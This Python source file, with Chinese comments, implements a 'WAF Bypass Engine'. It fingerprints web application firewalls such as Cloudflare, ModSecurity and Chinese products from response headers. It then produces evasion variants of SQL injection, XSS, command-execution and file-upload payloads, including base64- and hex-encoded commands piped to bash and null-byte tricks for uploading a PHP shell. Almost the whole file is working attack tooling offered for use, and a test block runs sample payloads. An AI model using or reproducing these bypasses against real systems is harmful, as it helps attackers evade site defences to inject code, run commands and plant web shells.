"""
WAF Bypass Engine - WAF绕过引擎
智能绕过各种WAF/IDS防护
"""

import re
import random
import urllib.parse
from typing import List, Optional, Dict


class WAFBypass:
    """WAF绕过引擎"""
    
    # WAF指纹特征
    WAF_SIGNATURES = {
        'Cloudflare': ['__cfduid', 'cf-ray', 'cloudflare'],
        'AWS WAF': ['x-amzn-requestid', 'x-amz-cf-id'],
        'Akamai': ['akamai', 'ak-bmsc'],
        'ModSecurity': ['mod_security', 'NOYB'],
        'F5 BIG-IP': ['BigIP', 'F5', 'TS'],
        'Imperva': ['incap_ses', 'visid_incap'],
        'Barracuda': ['barra_counter_session'],
        'Fortinet': ['FortiWeb', 'FORTIWAFSID'],
        'Alibaba Cloud': ['ali_cdn', 'aliyun'],
        '安全狗': ['safedog', 'WAF/2.0'],
        '宝塔': ['Bt-Panel', 'BT_PANEL'],
        '云锁': ['yunsuo', 'YUNSUO'],
    }
    
    def __init__(self):
        self.detected_waf = None
    
    def detect_waf(self, headers: Dict[str, str], body: str = '') -> Optional[str]:
        """
        检测WAF类型
        
        Args:
            headers: HTTP响应头
            body: HTTP响应体
        
        Returns:
            WAF类型，如果未检测到则返回None
        """
        headers_lower = {k.lower(): v.lower() for k, v in headers.items()}
        body_lower = body.lower()
        
        for waf_name, signatures in self.WAF_SIGNATURES.items():
            for sig in signatures:
                sig_lower = sig.lower()
                # 检查响应头
                for header_value in headers_lower.values():
                    if sig_lower in header_value:
                        self.detected_waf = waf_name
                        return waf_name
                # 检查响应体
                if sig_lower in body_lower:
                    self.detected_waf = waf_name
                    return waf_name
        
        # 检查常见WAF拦截特征
        block_keywords = ['blocked', 'forbidden', 'access denied', 'waf', 'firewall']
        for keyword in block_keywords:
            if keyword in body_lower:
                self.detected_waf = 'Generic WAF'
                return 'Generic WAF'
        
        return None
    
    def bypass_sqli_waf(self, payload: str, waf_type: Optional[str] = None) -> List[str]:
        """
        绕过SQL注入WAF
        
        Args:
            payload: 原始SQL注入payload
            waf_type: WAF类型
        
        Returns:
            绕过payload列表
        """
        bypassed = []
        
        # 1. 注释符绕过
        bypassed.append(payload.replace(' ', '/**/'))
        bypassed.append(payload.replace(' ', '/*comment*/'))
        bypassed.append(payload.replace(' ', '--+'))
        
        # 2. 大小写混淆
        bypassed.append(self._randomize_case(payload))
        bypassed.append(payload.upper())
        bypassed.append(payload.lower())
        
        # 3. 内联注释
        if 'UNION' in payload.upper():
            bypassed.append(payload.replace('UNION', '/*!50000UNION*/'))
            bypassed.append(payload.replace('UNION', 'UNION/*!50000ALL*/'))
            bypassed.append(payload.replace('SELECT', '/*!50000SELECT*/'))
        
        # 4. 编码绕过
        bypassed.append(urllib.parse.quote(payload))
        bypassed.append(urllib.parse.quote(urllib.parse.quote(payload)))  # 双重编码
        
        # 5. 空白字符替换
        bypassed.append(payload.replace(' ', '%09'))  # Tab
        bypassed.append(payload.replace(' ', '%0a'))  # 换行
        bypassed.append(payload.replace(' ', '%0d'))  # 回车
        bypassed.append(payload.replace(' ', '%0b'))  # 垂直制表符
        
        # 6. 等价函数替换
        bypassed.append(payload.replace('SUBSTRING', 'SUBSTR'))
        bypassed.append(payload.replace('ASCII', 'ORD'))
        bypassed.append(payload.replace('BENCHMARK', 'SLEEP'))
        
        # 7. 括号绕过
        if 'AND' in payload.upper():
            bypassed.append(payload.replace('AND', ')AND('))
        
        # 8. 特定WAF绕过
        if waf_type == 'Cloudflare':
            # Cloudflare特定绕过
            bypassed.append(payload.replace('UNION', 'UNION/**/ALL'))
            bypassed.append(payload.replace('SELECT', 'SELECT/**/'))
        
        elif waf_type == 'ModSecurity':
            # ModSecurity特定绕过
            bypassed.append(payload.replace(' ', '%20'))
            bypassed.append(payload.replace('=', '%3d'))
        
        elif waf_type in ['安全狗', '云锁', '宝塔']:
            # 国产WAF绕过
            bypassed.append(payload.replace('UNION', 'union'))
            bypassed.append(payload.replace(' ', '/**/'))
            bypassed.append(payload.replace('SELECT', 'SeLeCt'))
        
        return bypassed
    
    def bypass_xss_waf(self, payload: str, waf_type: Optional[str] = None) -> List[str]:
        """
        绕过XSS WAF
        
        Args:
            payload: 原始XSS payload
            waf_type: WAF类型
        
        Returns:
            绕过payload列表
        """
        bypassed = []
        
        # 1. 标签变形
        if '<script>' in payload.lower():
            bypassed.append(payload.replace('<script>', '<ScRiPt>'))
            bypassed.append(payload.replace('<script>', '<script/x>'))
            bypassed.append(payload.replace('<script>', '<script/src>'))
            bypassed.append(payload.replace('<script>', '<script\x00>'))
        
        # 2. 事件处理器
        bypassed.append('<img src=x onerror=alert(1)>')
        bypassed.append('<svg onload=alert(1)>')
        bypassed.append('<body onload=alert(1)>')
        bypassed.append('<input onfocus=alert(1) autofocus>')
        
        # 3. 编码绕过
        bypassed.append(self._html_entity_encode(payload))
        bypassed.append(self._unicode_encode(payload))
        bypassed.append(urllib.parse.quote(payload))
        
        # 4. 大小写混淆
        bypassed.append(self._randomize_case(payload))
        
        # 5. 空格替换
        bypassed.append(payload.replace(' ', '/'))
        bypassed.append(payload.replace(' ', '\t'))
        bypassed.append(payload.replace(' ', '\n'))
        
        # 6. 注释插入
        bypassed.append(payload.replace('alert', 'a/**/lert'))
        bypassed.append(payload.replace('script', 'scr/**/ipt'))
        
        return bypassed
    
    def bypass_rce_waf(self, payload: str, waf_type: Optional[str] = None) -> List[str]:
        """
        绕过RCE WAF
        
        Args:
            payload: 原始RCE payload
            waf_type: WAF类型
        
        Returns:
            绕过payload列表
        """
        bypassed = []
        
        # 1. 变量拼接
        if 'whoami' in payload:
            bypassed.append('who$()ami')
            bypassed.append('who${x}ami')
            bypassed.append('w""hoami')
            bypassed.append("w''hoami")
        
        # 2. 通配符
        bypassed.append(payload.replace('cat', 'c?t'))
        bypassed.append(payload.replace('cat', 'c*t'))
        bypassed.append(payload.replace('cat', 'ca[t]'))
        
        # 3. 换行符绕过
        bypassed.append(payload.replace(';', '\n'))
        bypassed.append(payload.replace('|', '\n'))
        
        # 4. Base64编码
        import base64
        cmd_b64 = base64.b64encode(payload.encode()).decode()
        bypassed.append(f'echo {cmd_b64}|base64 -d|bash')
        
        # 5. 反斜杠绕过
        bypassed.append(payload.replace('/', '\\/'))
        
        # 6. 环境变量
        bypassed.append('$PATH' + payload)
        bypassed.append('${PATH:0:1}' + payload)
        
        # 7. 十六进制编码
        hex_payload = ''.join([f'\\x{ord(c):02x}' for c in payload])
        bypassed.append(f'echo -e "{hex_payload}"|bash')
        
        return bypassed
    
    def bypass_file_upload_waf(self, filename: str, waf_type: Optional[str] = None) -> List[str]:
        """
        绕过文件上传WAF
        
        Args:
            filename: 原始文件名
            waf_type: WAF类型
        
        Returns:
            绕过文件名列表
        """
        bypassed = []
        
        # 1. 双扩展名
        bypassed.append(filename + '.jpg')
        bypassed.append(filename + '.png')
        bypassed.append(filename + '.gif')
        
        # 2. %00截断
        bypassed.append(filename + '%00.jpg')
        bypassed.append(filename + '\x00.jpg')
        
        # 3. 大小写混淆
        if filename.endswith('.php'):
            bypassed.append(filename.replace('.php', '.PHP'))
            bypassed.append(filename.replace('.php', '.Php'))
            bypassed.append(filename.replace('.php', '.pHp'))
        
        # 4. 特殊扩展名
        bypassed.append(filename.replace('.php', '.php3'))
        bypassed.append(filename.replace('.php', '.php4'))
        bypassed.append(filename.replace('.php', '.php5'))
        bypassed.append(filename.replace('.php', '.phtml'))
        
        # 5. 空格绕过
        bypassed.append(filename + ' ')
        bypassed.append(filename + '  ')
        
        # 6. 点号绕过
        bypassed.append(filename + '.')
        bypassed.append(filename + '..')
        
        return bypassed
    
    def _randomize_case(self, text: str) -> str:
        """随机大小写"""
        return ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in text)
    
    def _html_entity_encode(self, text: str) -> str:
        """HTML实体编码"""
        return ''.join(f'&#{ord(c)};' for c in text)
    
    def _unicode_encode(self, text: str) -> str:
        """Unicode编码"""
        return ''.join(f'\\u{ord(c):04x}' for c in text)


# 测试代码
if __name__ == '__main__':
    waf = WAFBypass()
    
    print("=== Test 1: WAF Detection ===")
    headers = {'Server': 'cloudflare', 'CF-RAY': '12345'}
    detected = waf.detect_waf(headers)
    print(f"Detected WAF: {detected}")
    
    print("\n=== Test 2: SQL Injection Bypass ===")
    sqli_payload = "1' UNION SELECT 1,2,3--"
    bypassed = waf.bypass_sqli_waf(sqli_payload, 'Cloudflare')
    for i, p in enumerate(bypassed[:5], 1):
        print(f"{i}. {p}")
    
    print("\n=== Test 3: XSS Bypass ===")
    xss_payload = "<script>alert(1)</script>"
    bypassed = waf.bypass_xss_waf(xss_payload)
    for i, p in enumerate(bypassed[:5], 1):
        print(f"{i}. {p}")
    
    print("\n=== Test 4: RCE Bypass ===")
    rce_payload = "whoami"
    bypassed = waf.bypass_rce_waf(rce_payload)
    for i, p in enumerate(bypassed[:5], 1):
        print(f"{i}. {p}")
    
    print("\n=== Test 5: File Upload Bypass ===")
    filename = "shell.php"
    bypassed = waf.bypass_file_upload_waf(filename)
    for i, p in enumerate(bypassed[:5], 1):
        print(f"{i}. {p}")
    
    print("\n✅ WAF Bypass Engine测试完成！")
